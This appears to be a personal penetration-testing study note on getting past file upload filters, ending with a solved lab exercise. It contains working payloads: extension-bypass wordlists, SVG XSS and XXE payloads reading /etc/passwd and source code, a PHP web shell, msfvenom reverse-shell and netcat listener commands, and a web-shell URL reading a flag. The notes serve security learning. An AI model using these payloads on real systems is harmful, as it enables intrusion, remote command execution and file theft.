

![[Pasted image 20260605162415.png]]

---
# **Extension Filtering**

## `Whitelist Bypass`

Whitelists usually wait to see a special extension in a file, but not a the end   
this could work :**`bash.jpg.php`** 

This regex cover is stricter and prevent double extension.
```php
if (!preg_match('/^.*\.(jpg|jpeg|png|gif)$/', $fileName))
```

## `Whitelist Characters injection bypass`

![[Pasted image 20260604224326.png]]
exemple : `shell.php%00.jpg`

> Script to generate character injection list
```bash
for char in '%20' '%0a' '%00' '%0d0a' '/' '.\\' '.' '…' ':'; do
	for ext in '.php' '.phps' '.jpeg.php' '.jpg.php' '.png.php' '.php3' '.php4' '.php5' '.php7' '.php8' '.pht' '.phar' '.phpt' '.pgif' '.phtml' '.phtm' '.php%00.gif' '.php\x00.gif' '.php%00.png' '.php\x00.png' '.php%00.jpg' '.php\x00.jpg' '.inc' ; do
		echo "bash$char$ext.jpg" >> wordlist.txt
		echo "bash$ext$char.jpg" >> wordlist.txt
		echo "bash.jpg$char$ext" >> wordlist.txt
		echo "bash.jpg$ext$char" >> wordlist.txt
	done
done
```

---
# **Content / Type Filtering**

There are two common methods for validating the file content: `Content-Type Header` or `File Content`

![[Pasted image 20260605162610.png]]

We may start by fuzzing the Content-Type header with SecLists' [Content-Type Wordlist](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt) through Burp

> Filter a list with only a certain `Type` :
```shell
cat web-all-content-types.txt | grep 'image/' > image-content-types.txt
```

**Note:** A file upload HTTP request has two Content-Type headers, one for the attached file (at the bottom), and one for the full request (at the top). We usually need to modify the file's Content-Type header, but in some cases the request will only contain the main Content-Type header (e.g. if the uploaded content was sent as `POST` data), in which case we will need to modify the main Content-Type header.

## MIME-Type / Signature Filtering

This is usually done by inspecting the first few bytes of the file's content, which contain the [File Signature](https://en.wikipedia.org/wiki/List_of_file_signatures) or [Magic Bytes](https://web.archive.org/web/20240522030920/https://opensource.apple.com/source/file/file-23/file/magic/magic.mime).

For example, if a file starts with (`GIF87a` or `GIF89a`), this indicates that it is a `GIF`
![[Pasted image 20260605224238.png]]

![[Pasted image 20260605224338.png]]

> Tricking with `GIF8` mime-type
![[Pasted image 20260605224412.png]]

## XSS with File Upload

### SVG
XSS attacks can also be carried with `SVG` images, along with several other attacks. `Scalable Vector Graphics (SVG)`
```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"> <svg xmlns="http://www.w3.org/2000/svg" version="1.1" width="1" height="1"> <rect x="1" y="1" width="1" height="1" fill="green" stroke="black" /> <script type="text/javascript">alert(window.origin);</script> </svg>
```

### XXE - Read System File
The following example can be used for an SVG image that leaks the content of `/etc/passwd`
```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]> <svg>&xxe;</svg>
```

### XXE - Read Application Source Code
To use XXE to **read source** code in PHP web applications, we can use the following payload in our SVG image:
```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]> <svg>&xxe;</svg>
```


---
# **Ressources Part**


## Reverse shell

| Link                                                                    | Techno |
| ----------------------------------------------------------------------- | ------ |
| [php-reverse-shell](https://github.com/pentestmonkey/php-reverse-shell) | PHP    |
| []()                                                                    |        |
| []()                                                                    |        |
| []()                                                                    |        |
## Web shell

> This one is the basic php webshell
```php
<?php system($_REQUEST['cmd']); ?>
```

| Link                                                                            | Techno            |
| ------------------------------------------------------------------------------- | ----------------- |
| [Web-Shells](https://github.com/danielmiessler/SecLists/tree/master/Web-Shells) | multi techno list |
| [phpbash](https://github.com/Arrexel/phpbash)                                   | PHP               |
|                                                                                 |                   |
| []()                                                                            |                   |
## Wordlists

- [web-extensions.tx](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-extensions.txt)
- [PHP extensions.lst](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Upload%20Insecure%20Files/Extension%20PHP/extensions.lst)
- [Extension.asp]([https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP"))


## TODO

1. msfvenom -p php/reverse_php LHOST=OUR_IP LPORT=OUR_PORT -f raw > reverse.php
    
2. nc -lvnp OUR_PORT




## Lab exemple


---
##### The above server employs Client-Side, Blacklist, Whitelist, Content-Type, and MIME-Type filters to ensure the uploaded file is an image. Try to combine all of the attacks you learned so far to bypass these filters and upload a PHP file and read the flag at "/flag.txt"

answer :

![[Pasted image 20260606132926.png]]

![[Pasted image 20260606132942.png]]

http://154.57.164.66:30354/profile_images/bash.jpg.phar?cmd=cat+/flag.txt

---
